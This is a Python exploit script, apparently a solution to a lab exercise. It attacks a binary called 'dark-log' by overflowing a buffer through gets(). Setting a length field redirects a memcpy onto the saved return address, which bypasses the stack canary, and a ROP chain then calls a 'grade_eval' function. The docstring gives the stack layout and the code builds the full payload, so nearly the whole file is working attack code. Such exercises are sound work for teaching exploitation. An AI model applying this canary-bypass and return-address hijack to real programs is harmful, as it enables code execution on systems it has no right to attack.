#!/usr/bin/env python3
"""Task 4: bypass the stack canary in attack/dark-log.

`input` in dark-log keeps a `struct log_frame` on the stack:

    [rbp - 0x120 .. rbp - 0x0a1]  char expression[128]
    [rbp - 0x0a0 .. rbp - 0x021]  char logMsg[128]
    [rbp - 0x020 .. rbp - 0x01d]  int  len
    [rbp - 0x01c .. rbp - 0x015]  char pad[8]
    [rbp - 0x008 .. rbp - 0x001]  canary

`gets(f.expression)` overflows expression, but we stop after setting `len` and
never touch the canary.  Setting `len = 0xa8` (168) makes the later
`memcpy(f.logMsg + f.len, f.expression, 128)` write our first 128 input bytes
at `logMsg + 0xa8 == rbp + 8` — the saved return address — while leaving the
canary intact.  The ROP chain then sets rdi = 4 and calls grade_eval
(0x401677); the extra `ret` keeps printf aligned.
"""
import struct
import sys

rop = (
    struct.pack("<Q", 0x4018A3)   # pop rdi ; ret
    + struct.pack("<Q", 4)        # rdi = 4
    + struct.pack("<Q", 0x4018A4) # ret (stack alignment)
    + struct.pack("<Q", 0x401677) # grade_eval
)

payload = (
    rop
    + b"A" * (128 - len(rop))     # pad the 128 bytes copied over the return address
    + b"B" * 128                  # expression[128..255] (fills logMsg)
    + struct.pack("<I", 0xA8)     # len = 168  ->  logMsg + len == rbp + 8
)

sys.stdout.buffer.write(payload)
